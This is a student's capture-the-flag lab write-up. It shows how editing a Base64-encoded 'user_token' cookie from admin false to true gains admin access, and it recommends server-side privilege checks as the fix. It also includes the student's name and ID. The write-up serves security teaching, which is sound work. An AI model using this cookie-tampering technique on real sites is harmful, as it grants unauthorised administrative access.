Write-up Session Cookie
=============================

Organisational
--------------

**Name**: `Luca Artinian`  
**Student ID**: `2052772`  
**Exercise**: `03_session_cookie`

**Permission granted**: `Yes`


Write-up
--------

### 1. Flag

**Flag**: `SPRITZ:{cookies_are_untrusted_user_inputs}`

### 2. Vulnerability

**Name**: Granting Admin Privileges by Editing a Cookie

**Description**: Users can gain admin privileges by modifying the information stored in the browser's `user_token` cookie.

**How did you identify it?**: The webpage welcomed Alice but stated that only admins were allowed. Inspecting *Developer Tools -> Network -> Request Headers*, I found a cookie containing the following **user token**:

```text
user_token=eyJ1c2VyIjogIkFsaWNlIiwgImFkbWluIjogZmFsc2V9
```

Decoding this *Base64* value in the shell with `echo eyJ1c2VyIjogIkFsaWNlIiwgImFkbWluIjogZmFsc2V9 | base64 -d` revealed the following:

```json
{"user": "Alice", "admin": false}
```


### 3. Weakness

**Description**: The server blindly trusts the `admin` value stored in the browser cookie, without verifying that it hasn't been modified.


### 4. Exploit

**Name**: Cookie Modification

**Description**: This reminded me of the JWT exercise from CH06. Since users can edit cookies, I tried changing the JSON to:

```json
{"user": "Alice", "admin": true}
```

I encoded it back into *Base64* in the shell with `echo -n '{"user": "Alice", "admin": true}' | base64` giving me the newly encoded *Base64* value: 

`eyJ1c2VyIjogIkFsaWNlIiwgImFkbWluIjogdHJ1ZX0=`

I then went to *Application -> Cookies*, replaced the original **user token** value, saved it and reloaded the page.

This displayed:

```text
Welcome to the admin panel.
Here is SPRITZ:{cookies_are_untrusted_user_inputs}
```

**How does it work? (Cause/Effect)**: The server accepted the modified `admin` field as if it were trustworthy, granting administrative access to Alice.


### 5. Countermeasures

**Name and briefly describe one Countermeasure**: Have the server determine privileges using trusted server-side information instead of trusting the cookie.

**How would it affect your exploit?**: Changing `admin` to `true` would no longer grant admin access.


### 6. Comments

I noticed that cookies from an earlier challenge were still showing in Chrome, which initially threw me off. Opening a guest window resolved this.
